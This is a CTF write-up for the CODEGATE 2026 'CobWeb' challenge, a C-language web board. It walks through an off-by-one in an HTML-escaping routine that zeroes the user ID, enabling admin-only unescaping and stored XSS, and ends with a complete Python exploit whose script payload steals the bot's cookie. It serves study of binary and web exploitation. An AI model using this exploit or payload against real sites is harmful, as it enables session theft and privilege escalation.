---
title: "[CODEGATE 2026 Junior Qualifiers] CobWeb Write-Up"
published: 2026-04-24
category: CTF
description: An analysis of an off-by-one error and stored cross-site scripting in the CobWeb challenge.
tags: [CTF, writeup, codegate2026]
draft: false
---

# CODEGATE: CobWeb

I learned a great deal from `conero`, but I did not finish it. I suspect I spent too much of the available time on other commitments.

This article instead examines **CobWeb**, one of the `pwnable` challenges I solved. An appendix provides a more readable reconstruction of the relevant code.

---
## Description
> I wanted to create a web application.. but It remains unclear how to use web frameworks.
> So I decided to use pure C to make a web application!

I found this challenge relatively straightforward. Its combination of web security and binary exploitation made it particularly interesting.

- **Category**: Pwn
- **Topic**: A web application written in C

---
## Static analysis
#### Binary metadata and supporting files
I initially opened Ghidra before collecting basic metadata with tools such as `nm` and `strings`. This was inefficient, so the discussion begins with the binary format. The executable is stripped, limiting the information available from its symbols.
```bash
./board_server: ELF 64-bit LSB shared object, x86-64, version 1 (SYSV),
dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2,  
BuildID[sha1]=c77cc115ae1be0d5856540a5f38e881fdc41cf0d, for GNU/Linux 3.2.0, stripped
```

The remaining challenge files are available in the `ctf-archives` repository. The following excerpts provide the relevant configuration.

The `ctf.xinetd` service definition specifies the launcher:
```bash
# ctf.xinetd
service ctf
{
    disable         = no
    socket_type     = stream
    wait            = no
    user            = root
    server          = /home/ctf/run.sh
    log_on_failure  += USERID
    port            = 9883
    type            = UNLISTED
    protocol        = tcp
    flags           = REUSE
}
```
The launcher runs `run.sh`:
```sh
#!/bin/bash
RAND=$(od -An -N2 -tu2 /dev/urandom | tr -d ' ')
NUM=$((RAND % 50001 + 10000))
timeout 60 su -c "/home/ctf/board_server $NUM" ctf
rm -rf /home/ctf/data/board_${NUM}.db
```

The **server launcher** listens on port `9883`. The **web server** runs on a randomly selected port between `10000` and `60000`.

The following excerpt from `bot.py` shows how the bot configures its browser:
```python
def read_url(url, flag, session_id):...
    try:
        driver.add_cookie({"name": "session_id", "value": session_id})
        driver.add_cookie({"name": "flag", "value": flag})
        driver.get(url)...
    except:...
```
The bot visits `/post/{id}`.
This behavior suggests an XSS-oriented attack surface.

---
#### Inspecting embedded strings
The output of `strings` includes the following entries:
```bash
/board
/login
/register
/logout
session_id=; Max-Age=0
/post/new
/post/...
/delete...
/post/%d
/report...
/post/%d/edit
/post/new
```

Two groups of strings were particularly relevant:

1. HTTP endpoints
2. SQL statements

The embedded SQL includes the following queries:
```sql
... (CREATE omitted)
INSERT INTO users (id, username, password) VALUES (0, 'admin', 'x$x')
INSERT INTO posts (user_id, title, content) VALUES (?,?,?);
UPDATE posts SET title =?, content =?, user_id = 0 WHERE id =?;
UPDATE posts SET title =?, content =? WHERE id =? AND user_id =?;
```
The **administrator account has ID `0`**. One `UPDATE` statement explicitly **sets** `user_id=0`.

If ordinary users can edit administrator-authored posts, the authorization boundary is already invalid.

I interpreted `x$x` as a representation of a hashed password, but the actual password was unclear.

---
## Static analysis of the update path
The approach examined here does not require the administrator password. I chose to work through the implementation myself to gain more experience.

---
#### Off-by-one error

The request handler processes post edits as follows:
```c
// handle_client_request @ 0x00102ba0 (summation)
if (method == POST && path matches "/post/<id>/edit") {
    title = thunk_extract_form_field_value(..., "title");
    content = thunk_extract_form_field_value(..., "content");
    op_result = update_post(post_id, sess_user_id, title, content);
}
```
The request handler itself appears straightforward. The first sign of a problem occurs in `update_post()`, summarized below:

```c
// update_post @ 0x001045c0
FUN_00105270(puVar1, param_3, 0x600);   // title escape
FUN_00105270(puVar2, param_4, 0x6000);  // content escape

if (*(int *)(puVar5 + 0x4ff0) == 0) {
    // admin path: ownership check without update
    sqlite3_prepare_v2(db,
      "UPDATE posts SET title=?, content=?, user_id=0 WHERE id=?;",...);
} else {
    // normal path: ownership check
    sqlite3_prepare_v2(db,
      "UPDATE posts SET title=?, content=? WHERE id=? AND user_id=?;",...);
}
```

The decompiler’s use of negative offsets made the argument flow difficult to follow. The relevant assignment is `*(undefined4 *)(puVar5 + 0x4ff0) = param_2;`. The second parameter holds the `uid`, and a value of zero selects the administrator branch.

The next operation of interest is HTML escaping.

```c
  *(undefined8 *)(puVar5 + -0x1628) = 0x104638;
  html_escape(puVar1,param_3,0x600);
  *(undefined8 *)(puVar5 + -0x1628) = 0x104648;
  html_escape(puVar2,param_4,0x6000);
```
The following excerpt shows the implementation of `html_escape`:

```c
  cVar2 = *param_2;
  if (cVar2!= '\0') {
    uVar1 = 0;
    do {
      param_2 = param_2 + 1;
      switch(cVar2) {
      case '\"':
        builtin_strncpy(param_1 + uVar1,"&quot;",7);
        uVar1 = uVar1 + 6;
        break;
      default:
        param_1[uVar1] = cVar2;
        uVar1 = uVar1 + 1;
        break;
      case '&':
        builtin_strncpy(param_1 + uVar1,"&amp;",6);
        uVar1 = uVar1 + 5;
        break;
      case '\'':
        builtin_strncpy(param_1 + uVar1,"&#39;",6);
        uVar1 = uVar1 + 5;
        break;
      case '<':
        builtin_strncpy(param_1 + uVar1,"&lt;",5);
        uVar1 = uVar1 + 4;
        break;
      case '>':
        builtin_strncpy(param_1 + uVar1,"&gt;",5);
        uVar1 = uVar1 + 4;
      }
      cVar2 = *param_2;
    } while ((cVar2!= '\0') && (uVar1 <= param_3 - 6U));
    param_1 = param_1 + uVar1;
  }
  *param_1 = 0;
```

The loop continues while the next character is nonzero and `uVar1` is at most `param_3 - 6`. Depending on the character, the output position advances by one, four, five, or six bytes.

Each double quote (`"`) expands to six bytes. In the call `html_escape(puVar2,param_4,0x6000);`, the escaped output can fill the buffer exactly. The terminating null byte then falls one byte beyond the buffer.

I examined the stack frame to identify the adjacent field. The `content` buffer begins at `puVar5 + (-0x1010)`, **exactly `0x6000` bytes** before the user ID field. In this challenge, the resulting update attributed the post to the administrator.

---
#### XSS
```c
// render_post_detail_page @ 0x00105ab0
if (param_2[1] == 0) {
    FUN_00105370(tmp, param_2 + 0x192, 0x1000); // html_unescape
    content_ptr = tmp;
} else {
    content_ptr = param_2 + 0x192;              // decode No
}
```

When handling a `GET` request for a post, the renderer calls `html_unescape()` if `uid` is `0`. This behavior results in **stored cross-site scripting (XSS)**.

I returned to `bot.py` to determine how the bot visits a post.

```python
port = sys.argv[1]
post = sys.argv[2]
session_id = sys.argv[3]...
if __name__ == "__main__":
    print(read_url(f"http://127.0.0.1:{port}/post/{post}/", FLAG, session_id))
```

The bot receives a port, post identifier, and session ID and visits the corresponding post with the flag set. In `board_server`, the function `ulong submit_post_report(undefined4 param_1)` invokes the bot as shown below:
```c
...

  __snprintf_chk(auStack_358,0x10,2,0x10,"%d",g_server_port);
  __snprintf_chk(local_348,0x10,2,0x10,"%d",param_1);
  lVar2 = create_session(0,"admin");
  if (lVar2!= 0) {
    __snprintf_chk(local_238,0x200,2,0x200,"/usr/bin/python3 /home/ctf/bot.py %s %s %s",auStack_ 358,
                   local_348,lVar2);
    __stream = popen(local_238,"r");...
```

The sequence observed in the challenge was as follows:

- The `POST /post/<id>/edit` request triggered the off-by-one error in `html_escape`.
- The value of `sess_user_id` changed to `0`.
- The administrator branch of `update_post` saved the post with `user_id=0`.
- The detail page applied `html_unescape`, enabling stored XSS.
- A report prompted the bot to visit the post.
- The flag was recovered.

---
## Exploit
By the time I prepared this write-up, I needed to reproduce the result locally. I had retained the original exploit code.

```python
#!/usr/bin/env python3
"""
Local reproduction exploit for CobWeb challenge.

Run inside container:
  python3 /home/ctf/exploit_local.py
"""

import http.client
import os
import re
import socket
import sys
import time
import urllib.parse

HOST = os.getenv("HOST", "127.0.0.1")
PORT = int(os.getenv("PORT", "9883"))


def boot(host=HOST, port=PORT):
    s = socket.create_connection((host, port), timeout=15)
    s.settimeout(1.5)
    buf = b""
    for _ in range(30):
        try:
            d = s.recv(4096)
            if not d:
                break
            buf += d
            if b"http://localhost:" in buf:
                break
        except Exception:
            time.sleep(0.1)
    txt = buf.decode("latin1", "ignore")
    m = re.search(r"port\s+(\d+)", txt)
    if not m:
        raise RuntimeError(f"Cannot parse port from banner: {txt!r}")
    return s, int(m.group(1)), txt


class Client:
    def __init__(self, host, port):
        self.host = host
        self.port = port
        self.jar = {}

    def req(self, path, method="GET", data=None, headers=None, raw_body=None):
        c = http.client.HTTPConnection(self.host, self.port, timeout=10)
        h = {"Host": self.host}
        if self.jar:
            h["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.jar.items())
        if headers:
            h.update(headers)
        body = raw_body
        if data is not None:
            body = urllib.parse.urlencode(data)
            h["Content-Type"] = "application/x-www-form-urlencoded"
        if body is not None:
            h["Content-Length"] = str(len(body))
        c.request(method, path, body=body, headers=h)
        r = c.getresponse()
        rb = r.read()
        sc = r.getheader("Set-Cookie")
        if sc:
            kv = sc.split(";", 1)[0]
            if "=" in kv:
                k, v = kv.split("=", 1)
                if v:
                    self.jar[k] = v
                elif k in self.jar:
                    del self.jar[k]
        loc = r.getheader("Location")
        st = r.status
        c.close()
        return st, rb, loc


def html_encode_len(s):
    n = 0
    for c in s:
        if c in "<>":
            n += 4
        elif c == "&":
            n += 5
        elif c == '"':
            n += 6
        elif c == "'":
            n += 5
        else:
            n += 1
    return n


def build_payload():
    xss = (
        "<script>"
        "var x=new XMLHttpRequest();"
        "x.open('POST','/post/new',false);"
        "x.send(new URLSearchParams({title:'f',content:document.cookie}))"
        "</script>"
    )

    target = 0x6000
    xss_enc = html_encode_len(xss)
    remaining = target - xss_enc
    pad = remaining % 6
    num_quotes = (remaining - pad) // 6
    content = xss + ("A" * pad) + ('"' * num_quotes)
    total = html_encode_len(content)
    assert total == target, f"encoded length {total}!= {target}"
    return content


def main():
    print(f"[*] Connecting to launcher {HOST}:{PORT}")
    keep, webport, banner = boot()
    print(f"[*] Parsed web port: {webport}")
    print(f"[*] Banner: {banner.strip()[:200]}")

    cli = Client("127.0.0.1", webport)

    # Register/login
    base = "pwn" + str(int(time.time() * 1000))[-8:]
    logged = False
    for i in range(10):
        user = f"{base}{i}"
        cli.req("/register", "POST", {"username": user, "password": "pass1234"})
        cli.req("/login", "POST", {"username": user, "password": "pass1234"})
        if "session_id" in cli.jar:
            print(f"[+] Logged in as {user}")
            logged = True
            break
    if not logged:
        raise RuntimeError("login failed")

    # Create base post
    pid = None
    for i in range(10):
        st, rb, loc = cli.req("/post/new", "POST", {"title": f"t{i}", "content": "x"})
        if st in (302, 303) and loc:
            m = re.search(r"/post/(\d+)", loc)
            if m:
                pid = int(m.group(1))
                break
        st2, rb2, _ = cli.req("/board")
        ids = [int(x) for x in re.findall(rb"/post/(\d+)", rb2)]
        if ids:
            pid = max(ids)
            break
    if pid is None:
        raise RuntimeError("post create failed")
    print(f"[+] Base post id={pid}")

    # Overwrite + XSS payload
    content = build_payload()
    raw = "title=xss&content=" + content
    st, rb, loc = cli.req(
        f"/post/{pid}/edit",
        "POST",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        raw_body=raw,
    )
    print(f"[*] Edit: status={st} loc={loc}")

    st, rb, _ = cli.req(f"/post/{pid}/")
    page = rb.decode("latin1", "ignore")
    if "<script>" in page:
        print("[+] Stored XSS appears in post page")
    else:
        print("[-] XSS not visible; exploit might have failed")

    # Trigger bot
    st, rb, _ = cli.req(f"/post/{pid}/report", "POST")
    print(f"[*] Report status={st}")
    time.sleep(8)

    # Fetch flag
    st, rb, _ = cli.req("/board")
    board = rb.decode("latin1", "ignore")
    ids = sorted(set(int(x) for x in re.findall(r"/post/(\d+)", board)))
    print(f"[*] Board ids: {ids}")
    flag = None
    for check_pid in ids:
        if check_pid == pid:
            continue
        st, rb, _ = cli.req(f"/post/{check_pid}/")
        body = rb.decode("latin1", "ignore")
        m = re.search(r"codegate2026\{[^}]+\}", body)
        if m:
            flag = m.group(0)
            break
        if "flag=" in body:
            m2 = re.search(r"flag=([^<\\s]+)", body)
            if m2:
                flag = m2.group(1)
                break

    keep.close()
    if flag:
        print(f"[+] FLAG: {flag}")
        return 0
    print("[-] Flag not found")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

---

**Appendix: Reconstructed request handler**
```c
// readable reconstruction (not exact original source)

typedef struct {
    int user_id;
    char username[64];
    char session_id[65];
} SessionCtx;

typedef struct {
    char method[16];          // "GET", "POST"
    char path[256];           // "/post/1/edit"
    char query[512];
    int header_count;
    char cookie[256];
    char body[0x2000];
} HttpRequest;

typedef struct {
    int status_code;
    char status_text[64];
    char content_type[64];
    char set_cookie[256];
    char location[256];
    char body[0x10000];
    int body_len;
} HttpResponse;

static int extract_session_id_from_cookie(const char *cookie, char out[65]) {
    const char *p = strstr(cookie, "session_id=");
    if (!p) return -1;
    p += 11; // strlen("session_id=")

    int i = 0;
    while (*p && *p!= ';' && i < 64) {
        out[i++] = *p++;
    }
    out[i] = '\0';
    return (i > 0)? 0 : -1;
}

void handle_client_request(int client_fd) {
    char raw_request_buf[0x2000] = {0};
    HttpRequest req = {0};
    HttpResponse resp = {0};
    SessionCtx sess = {0};
    char session_id_buf[65] = {0};

    // 1) receive + parse
    ssize_t n = recv(client_fd, raw_request_buf, 0x1fff, 0);
    if (n <= 0) goto END;

    if (parse_http_request(raw_request_buf, &req)!= 0) {
        init_http_response(&resp);
        render_error_page(&resp, 400, "Wrong request.");
        send_http_response(client_fd, &resp);
        goto END;
    }

    // 2) auth check from cookie
    int has_session = 0;
    if (req.cookie[0]!= '\0') {
        if (extract_session_id_from_cookie(req.cookie, session_id_buf) == 0) {
            has_session = (validate_session(session_id_buf, &sess) == 0);
        }
    }

    init_http_response(&resp);

    // ---------------- GET ----------------
    if (!strcmp(req.method, "GET")) {
        if (!strcmp(req.path, "/") ||!strcmp(req.path, "/board")) {
            if (!has_session) set_redirect_response(&resp, "/login");
            else render_board_page(&resp, &sess);
        }
        else if (!strcmp(req.path, "/login")) {
            if (!has_session) render_login_page(&resp, NULL);
            else set_redirect_response(&resp, "/board");
        }
        else if (!strcmp(req.path, "/register")) {
            if (!has_session) render_register_page(&resp, NULL);
            else set_redirect_response(&resp, "/board");
        }
        else if (!strcmp(req.path, "/logout")) {
            if (has_session) invalidate_session(session_id_buf);
            set_response_cookie(&resp, "session_id=; Max-Age=0");
        }
        else if (!strcmp(req.path, "/post/new")) {
            if (!has_session) set_redirect_response(&resp, "/login");
            else render_post_form_page(&resp, &sess, NULL);
        }
        else if (!strncmp(req.path, "/post/", 6)) {
            int post_id = 0;
            if (parse_positive_int(req.path + 6, &post_id)!= 0 || post_id < 1) {
                render_error_page(&resp, 400, "Wrong post ID.");
                goto SEND;
            }

            // /post/<id>/edit
            if (strstr(req.path, "/edit")) {
                Post p;
                if (fetch_post_by_id(post_id, &p)!= 0) {
                    render_error_page(&resp, 404, "Post not found.");
                } else if (p.user_id!= sess.user_id) {
                    render_error_page(&resp, 403, "Edit failed.");
                } else {
                    render_post_form_page(&resp, &sess, &p);
                }
            }
            // /post/<id>/delete
            else if (strstr(req.path, "/delete")) {
                Post p;
                if (fetch_post_by_id(post_id, &p)!= 0) {
                    render_error_page(&resp, 404, "Post not found.");
                } else if (p.user_id!= sess.user_id) {
                    render_error_page(&resp, 403, "Deletion failed.");
                } else {
                    render_delete_confirm_page(&resp, &p, &sess);
                }
            }
            // /post/<id> (detail)
            else {
                Post p;
                if (fetch_post_by_id(post_id, &p)!= 0) {
                    render_error_page(&resp, 404, "Post not found.");
                } else {
                    render_post_detail_page(&resp, &p, &sess);
                }
            }
        } else {
            render_error_page(&resp, 404, "Page not found.");
        }
    }

    // ---------------- POST ----------------
    else if (!strcmp(req.method, "POST")) {
        // POST /login
        if (!strcmp(req.path, "/login")) {
            char *username = extract_form_field_value(req.body, "username");
            char *password = extract_form_field_value(req.body, "password");

            if (!username ||!password) {
                render_login_page(&resp, "Please enter your ID and password.");
            } else {
                int uid = -1;
                if (verify_user_credentials(username, password, &uid) == 0) {
                    char *sid = create_session(uid, username);
                    if (!sid) {
                        render_login_page(&resp, "Session creation failed.");
                    } else {
                        char cookie[128];
                        snprintf(cookie, sizeof(cookie), "session_id=%s; HttpOnly", sid);
                        set_response_cookie(&resp, cookie);
                        set_redirect_response(&resp, "/board");
                        free(sid);
                    }
                } else {
                    render_login_page(&resp, "ID or password is incorrect.");
                }
            }

            free(username);
            free(password);
        }

        // POST /register
        else if (!strcmp(req.path, "/register")) {
            char *username = extract_form_field_value(req.body, "username");
            char *password = extract_form_field_value(req.body, "password");

            if (!username ||!password || strlen(username) < 3 || strlen(password) < 4) {
                render_register_page(&resp,
                    "ID must be at least 3 characters, password must be at least 4 characters.");
            } else if (create_user_account(username, password) == 0) {
                set_redirect_response(&resp, "/login");
            } else {
                render_register_page(&resp, "Registration failed. Please try again.");
            }

            free(username);
            free(password);
        }

        // POST /post/new
        else if (!strcmp(req.path, "/post/new")) {
            if (!has_session) {
                set_redirect_response(&resp, "/login");
            } else {
                char *title = extract_form_field_value(req.body, "title");
                char *content = extract_form_field_value(req.body, "content");
                if (!title ||!content ||!title[0]) {
                    render_error_page(&resp, 400, "Please enter a title.");
                } else if (create_post(sess.user_id, title, content) == 0) {
                    set_redirect_response(&resp, "/board");
                } else {
                    render_error_page(&resp, 500, "Post creation failed.");
                }
                free(title);
                free(content);
            }
        }

        // POST /post/<id>/(edit|delete|report)
        else if (!strncmp(req.path, "/post/", 6)) {
            if (!has_session) {
                set_redirect_response(&resp, "/login");
            } else {
                int post_id = 0;
                if (parse_positive_int(req.path + 6, &post_id)!= 0 || post_id < 1) {
                    render_error_page(&resp, 400, "Wrong post ID.");
                } else if (strstr(req.path, "/edit")) {
                    char *title = extract_form_field_value(req.body, "title");
                    char *content = extract_form_field_value(req.body, "content");
                    if (!title ||!content ||!title[0]) {
                        render_error_page(&resp, 400, "Please enter a title.");
                    } else if (update_post(post_id, sess.user_id, title, content) == 0) {
                        char loc[64];
                        snprintf(loc, sizeof(loc), "/post/%d", post_id);
                        set_redirect_response(&resp, loc);
                    } else {
                        render_error_page(&resp, 403, "Edit failed.");
                    }
                    free(title);
                    free(content);
                } else if (strstr(req.path, "/delete")) {
                    if (delete_post(post_id, sess.user_id) == 0) {
                        set_redirect_response(&resp, "/board");
                    } else {
                        render_error_page(&resp, 403, "Deletion failed.");
                    }
                } else if (strstr(req.path, "/report")) {
                    int r = submit_post_report(post_id);
                    if (r == 1) {
                        render_error_page(&resp, 200,
                            "Report has been submitted. Admin will check your post soon.");
                    } else if (r == 0) {
                        render_error_page(&resp, 500,
                            "Failed to submit report. Please try again later.");
                    } else {
                        render_error_page(&resp, 500,
                            "An error occurred while processing your report.");
                    }
                } else {
                    render_error_page(&resp, 404, "Page not found.");
                }
            }
        } else {
            render_error_page(&resp, 404, "Page not found.");
        }
    }

    // unsupported method
    else {
        render_error_page(&resp, 405, "This method is not allowed.");
    }

SEND:
    send_http_response(client_fd, &resp);

END:
    return;
}

```

---
## Further work

I delayed writing this article while balancing several commitments:

- Preparing for upcoming CTFs
- Documenting work I had not yet covered
- Preparing for time off
- Studying other topics as they arose

Several related write-ups remain pending. Completing them will require a more consistent review schedule.
